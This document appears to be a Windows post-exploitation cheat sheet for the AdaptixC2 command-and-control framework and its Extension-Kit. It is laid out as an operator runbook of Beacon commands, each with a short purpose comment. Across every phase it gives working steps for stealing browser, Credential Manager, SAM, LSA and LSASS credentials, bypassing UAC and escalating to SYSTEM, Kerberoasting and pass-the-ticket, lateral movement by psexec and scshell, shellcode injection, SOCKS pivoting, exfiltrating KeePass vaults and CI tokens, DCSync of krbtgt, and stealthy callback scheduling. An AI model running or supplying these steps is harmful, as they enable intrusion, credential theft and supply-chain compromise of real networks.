# AdaptixC2 Postex — Windows

Beacon / Windows Gopher + Extension-Kit.  
Sibling: [Linux](./adaptix-c2-postex-linux.md)

```bash
cd Extension-Kit && make
# Client: AxScript → Script manager → Load new → extension-kit.axs
```

Format: `command` · purpose on the `#` line (strip before pasting if you want).

---

## P1 — Stabilize + local SA

Know who you are, where you sit, what you can elevate — before you touch the wire.

```text
sleep 0
# Drop Beacon sleep → interactive. Required before socks / heavy tunnel work (Beacon does not auto-switch).

getuid
# Beacon token identity (native). Fast check: SYSTEM / user / impersonated?

whoami
# Ext-Kit: whoami /all style — groups, privileges, integrity. Richer than getuid.

env
# Process environment — PATH, USERDOMAIN, cloud/CI vars sitting in the session.

ipconfig
# Host IPv4, hostname, DNS — map local segment without spawning ipconfig.exe if you can help it.

arp
# L2 neighbors already talking to this box — soft next hops.

routeprint
# IPv4 routes — which networks this host can already reach.

listdns
# DNS cache peek — recent names the box resolved (infra / targets).

uptime
# How long the host has been up — reboot windows / patch cadence hint.

useridletime
# Is a human at the keyboard? High idle = safer for noisy UI moves.

process conn
# Processes with live TCP/RDP — browsers, VPN, RMM, their C2, your competition.

privcheck tokenpriv
# Dangerous privileges on current token (SeImpersonate, SeDebug, …) → potato path?

privcheck hijackablepath
# Writable PATH dirs → DLL/exe plant for elev.

privcheck unquotedsvc
# Unquoted service paths → classic local elev.

privcheck alwayselevated
# AlwaysInstallElevated registry — MSI elev path.

disks
# Mounted drives — where builds / backups / azp actually live.

dir C:\Users
# Profile list — who logs in here, where to hunt next.

dir C:\Users\*\Desktop /s
# Quick desktop sprawl (noise ↑ if deep /s everywhere — keep scoped).

findobj module amsi.dll
# Which processes loaded AMSI — injection / dump target selection.

findobj prochandle lsass.exe
# Who already holds handles to LSASS — dump/inject candidates.
```

---

## P2 — Soft loot (no elev)

Steal what the session already owns. No LSASS yet.

```text
credman
# Windows Credential Manager web/generic creds for current user.

autologon
# Registry autologon secrets if misconfigured.

get-netntlm
# Local SSPI NetNTLM challenge — little/no network. Crack or relay offline.

get-netntlm --no-ess
# Same, try disable session security (NetNTLMv1 path when it bites).

cookie-monster --chrome
# Chrome cookies/logins via BOF.

cookie-monster --edge
# Edge cookies/logins via BOF.

cookie-monster --firefox
# Firefox cookies/logins via BOF.

sauroneye -d C:\Users -f .env,.kdbx,.txt,.config,.yml,.json -k pass*,token*,secret*,PAT*,API*
# Hunt filenames (and patterns) under Users for vaults / tokens / notes.

sauroneye -d C:\Users -f .env,.yml,.json -k token*,PAT* -c -m 2048
# Same hunt but also scan file contents (−c). Slower / noisier — use after filename hits.

cat C:\Users\elena.rossi\Documents\notes.txt
# Peek first 2048 bytes only — confirm hit before full pull.

download C:\Users\elena.rossi\Documents\ops.kdbx
# Full file → teamserver Downloads. Real exfil.

download C:\Users\elena.rossi\AppData\Roaming\KeePass\KeePass.config.xml
# KeePass config often sits next to vaults — path hints / keys.
```

---

## P3 — Elevate (only if soft path is dead)

```text
potato-print --token
# SeImpersonate → SYSTEM token on this agent (PrintSpoofer-style). Prefer --token over --run.

potato-dcom --token
# Alternate potato via DCOM/PrintNotify when print path fails.

getsystem token
# Impersonate SYSTEM (+ TrustedInstaller group path) when available.

getuid
# Confirm elev stuck before dump/lateral.

uacbypass registryshellcmd C:\ProgramData\Update\svc_beacon.exe
# UAC bypass: ms-settings Shell\Open\command + ComputerDefaults → run YOUR Beacon EXE.

uacbybass sspi C:\ProgramData\Update\svc_beacon.exe
# UAC bypass via SSPI forge + CreateSvcRpc (spelling as shipped in Ext-Kit).

potato-print --run "C:\ProgramData\Update\svc_beacon.exe"
# One-shot SYSTEM process if you need a fresh Beacon instead of token swap.

rev2self
# Drop impersonation → original token when elev work is done.
```

---

## P4 — Creds (high IL only)

Mid-IL hashdump/nanodump → Access Denied. Elevate first.

```text
hashdump
# Local SAM NTLM hashes → Credentials store / PtH later.

lsadump_sam
# SAM via registry (admin). Auto-adds to Adaptix credentials.

lsadump_secrets
# LSA secrets (SYSTEM) — service passwords, DPAPI bits, autologon debris.

lsadump_cache
# Domain cached logons DCC2 (SYSTEM) — offline crack / spray later.

nanodump
# LSASS minidump for offline parse (PPL variants in Ext-Kit when stock fails).

askcreds -p "Outlook" -n "Re-authenticate to continue" -t 120
# CredUI phish on interactive desktop — high human burn; last resort.
```

---

## P5 — Tunnel + remote SA

```text
sleep 0
# Interactive again if you slept the Beacon.

socks start 1080
# SOCKS4/5 on teamserver/client via this agent. Operator tools → 127.0.0.1:1080.

# --- operator box (≤4 threads through SOCKS) ---
proxychains -q nxc smb 10.40.19.0/24 -u 'CORP\elena.rossi' -p 'REDACTED' --shares
# Soft share enum through pivot. Keep thread count low or Beacon proxy flakes.

proxychains -q nxc smb 10.40.19.90 -u 'CORP\elena.rossi' -H 'aad3b435b51404eeaad3b435b51404ee:fc525c9683e8fe067095ba2ddc1c1666' --shares
# PtH only when you actually have an NT hash from dump — not blind -H fantasy.

# --- back on Beacon ---
nbtscan 10.40.19.0/24
# NetBIOS discovery; auto-registers hosts into Targets (use -no-targets to skip).

nbtscan 10.40.19.0/24 -v -t 2000 -no-targets
# Verbose NetBIOS, 2s timeout, no target DB spam.

smartscan 10.40.19.90 -p 445,5985,22,3389
# Targeted ports on one host — quieter than full /24.

smartscan 10.40.19.0/24 -p standart
# Single-thread port scan: Win + SSH + common infra (spelling: standart).

smartscan 10.40.19.1-10.40.19.30 -p full
# Wide port set + DC ports — louder; use small ranges.

quser 10.40.19.90
# Who is logged on remotely — session targets for runas-session / theft timing.

taskhound 10.40.19.90 -save C:\Windows\Temp\th -grab-blobs
# Remote scheduled tasks XML + DPAPI blobs/masterkeys for offline decrypt (−grab-blobs needs −save).

socks stop
# Tear down SOCKS when done pivoting.
```

Modes: `fast` web+DB · `standart` +Win/SSH · `full` wide+DC

---

## P6 — Domain map

```text
ldapq computers
# Dump domain computers into TaskManager — target list without scripting LDAP by hand.

ldapsearch "(&(objectClass=user)(servicePrincipalName=*))" -a sAMAccountName,servicePrincipalName,memberof --dc dc01.corp.local
# Kerberoast candidates (users with SPN).

ldapsearch "(samaccountname=elena.rossi)" -a samaccountname,memberof,useraccountcontrol,servicePrincipalName --dc dc01.corp.local
# Confirm your foothold user: groups, UAC flags, SPNs.

ldapsearch "(&(objectCategory=person)(userAccountControl:1.2.840.113556.1.4.803:=4194304))" -a sAMAccountName --dc dc01.corp.local
# AS-REP roastable users (DONT_REQ_PREAUTH).

ldapsearch "(&(objectClass=computer)(operatingSystem=*Server*))" -a name,dNSHostName,operatingSystem --dc dc01.corp.local
# Server inventory for later jump/WinRM.

readlaps -target JUMP-BUILD-04 -dc dc01.corp.local
# Read LAPS password for a machine if your token can.
```

---

## P7 — Kerberos

```text
kerbeus triage
# Table of tickets in current (or all, if SYSTEM) sessions — see what you already hold.

kerbeus tgtdeleg
# Steal usable current-user TGT without elev (GSS delegate trick).

kerbeus kerberoasting /spn:HTTP/build-ci-03.corp.local /dc:dc01.corp.local
# Request crackable TGS for a specific SPN.

kerbeus asreproasting /user:svc_helpdesk /dc:dc01.corp.local /domain:CORP.LOCAL
# AS-REP for preauth-disabled user → offline crack.

# --- operator ---
hashcat -m 13100 ./tgs.hash /opt/wordlists/rockyou.txt --username
# Crack Kerberoast TGS (mode 13100). Adjust mode for AS-REP.

kerbeus asktgt /user:svc_build_ci /password:'BuildSpring2024!' /domain:CORP.LOCAL /dc:dc01.corp.local /ptt
# Password → TGT and inject into this logon session (/ptt wipes previous TGT).

kerbeus asktgt /user:svc_build_ci /rc4:FC525C9683E8FE067095BA2DDC1C1666 /domain:CORP.LOCAL /dc:dc01.corp.local /ptt
# NT hash → TGT when you have RC4 material instead of cleartext.

kerbeus ptt /ticket:doIF...BASE64...
# Inject an existing .kirbi (base64) into the session.

invoke winrm BUILD-CI-03 "cmd.exe /c whoami & hostname" -t 30000
# Use ticket/token over WinRM — prove access before loot commands.

kerbeus purge
# Clear Kerberos tickets from session before exit / before switching identities.
```

---

## P8 — Token + lateral

```text
token make svc_build_ci 'BuildSpring2024!' CORP.LOCAL 9
# Impersonate with cleartext (type 9 ≈ NewCredentials — good for network). Following tasks use this token.

token steal 4820
# Steal token from PID (Process Browser / ps list) — e.g. elevated helper.

runas-user svc_build_ci 'BuildSpring2024!' CORP.LOCAL "cmd.exe /c whoami /all" -o
# One-shot process as user with output capture (−o). −b = UAC bypass with admin creds.

runas-session 2 C:\ProgramData\Update\svc_beacon.exe
# Start binary in another interactive session via IHxHelpPaneServer.

upload C:\ops\payloads\svc_beacon.exe C:\ProgramData\Update\svc_beacon.exe
# Stage child Beacon on disk the current token can write (operator-local path → remote).

jump psexec -n SensrSvc -b update.exe -s C$ -p C:\Windows JUMP-BUILD-04 C:\ProgramData\Update\svc_beacon.exe
# PsExec-style service jump: remote service runs your binary. Camouflage name/path/share.

link smb 10.40.19.90 pipe_e19a
# Relink parent control to SMB Beacon child (pipe must match child listener build).

link tcp 10.40.19.90 8888
# Same for TCP Beacon child.

jump scshell JUMP-BUILD-04 C:\ProgramData\Update\svc_beacon.exe -n defragsvc -b update.exe -s C$ -p C:\Windows
# SCShell jump — service binary deploy (not fileless). Prefer idle on-demand services.

invoke winrm BUILD-CI-03 "cmd.exe /c type C:\\azp\\.token" -t 30000
# WinRM command as current token/ticket — loot without new agent. Flags after quoted command.

invoke winrm BUILD-CI-03 "powershell -c Get-ChildItem C:\\azp -Recurse -Filter *.env" -t 60000
# Longer WinRM probe; raise −t as needed. −b = background, no output.

invoke scshell JUMP-BUILD-04 defragsvc "cmd.exe /c whoami > C:\Windows\Temp\w.txt"
# Temp service-binpath abuse for a command — then read output via share/agent.

unlink
# Drop parent↔child link when child work is done (child may remain Unlink until killed).
```

SCShell service picks: `defragsvc` · `SensorService` · `SessionEnv` · `IKEEXT` · `spooler`

---

## P9 — Hunt CI / secrets → bank

```text
sauroneye -d C:\azp,D:\builds,C:\Users\svc_build -f .env,.yml,.yaml,.json,.xml -k token*,PAT*,NUGET*,DOCKER*,password*,secret*
# Focus hunt on build agents / service profiles — payday files.

download D:\builds\ci\build.env
# Pull CI env with tokens.

download C:\Users\svc_build\.docker\config.json
# Registry auth for supply-chain / image push abuse.

download C:\azp\.token
# Azure Pipelines / agent token style path — adjust to what sauroneye found.

execute-assembly C:\ops\tools\SharpKatz.exe --Command dcsync --User krbtgt --Domain CORP.LOCAL
# In-process .NET when you need DCSync-class actions and have the rights. Path is operator-local assembly.

inject-sec 1234 C:\ops\payloads\beacon.x64.bin
# Section-map inject shellcode into PID (shellcode file on operator FS).

inject-poolparty 2 1234 C:\ops\payloads\beacon.x64.bin
# Thread-pool inject variant 2 (TP_WORK). Pick PID from process conn / findobj.

inject-cfg 5678 C:\ops\payloads\beacon.x64.bin
# CFG pointer hijack inject (x64; explorer.exe often easy trigger).

screenshot_bof -n "desk-check"
# Stealthier screenshot BOF → Screenshots manager (vs Gopher screenshot).
```

---

## P10 — Exit cold

```text
socks stop
# Kill SOCKS so the pivot port is not left open.

unlink
# Disconnect linked children you are done with.

kerbeus purge
# No leftover tickets in the logon session.

terminate thread
# Kill Beacon thread, leave host process (quieter than killing the whole process).

terminate process
# Hard kill Beacon process when thread exit is not enough.

profile workingtime 09:00-18:00
# Only call home in local business hours — blend.

profile killdate '31.12.2026 00:00:00'
# Hard stop date/time (GMT+0). Set 0 to clear.
```

---

## Pocket card

| Need | Command |
|---|---|
| Interactive | `sleep 0` |
| Who am I | `getuid` → `whoami` |
| Soft creds | `credman` · `get-netntlm` · `cookie-monster --chrome` |
| Elev token | `potato-print --token` · `getsystem token` |
| Dump | `hashdump` · `nanodump` |
| Pivot | `socks start 1080` → tools ≤4 thr → `socks stop` |
| AD map | `ldapq computers` · `ldapsearch … --dc` |
| Roast | `kerbeus kerberoasting /spn:…` |
| Ticket | `kerbeus asktgt … /ptt` · `kerbeus purge` |
| Jump | `upload` → `jump psexec …` → `link smb …` |
| WinRM loot | `invoke winrm HOST "cmd …" -t 30000` |
| File hunt | `sauroneye -d … -f … -k …` → `download` |
| Exit | `socks stop` · `unlink` · `kerbeus purge` · `terminate thread` |

---

[Docs](https://adaptix-framework.gitbook.io/adaptix-framework) · [Beacon](https://adaptix-framework.gitbook.io/adaptix-framework/extenders/agents/beacon.md) · [Ext-Kit](https://github.com/Adaptix-Framework/Extension-Kit)
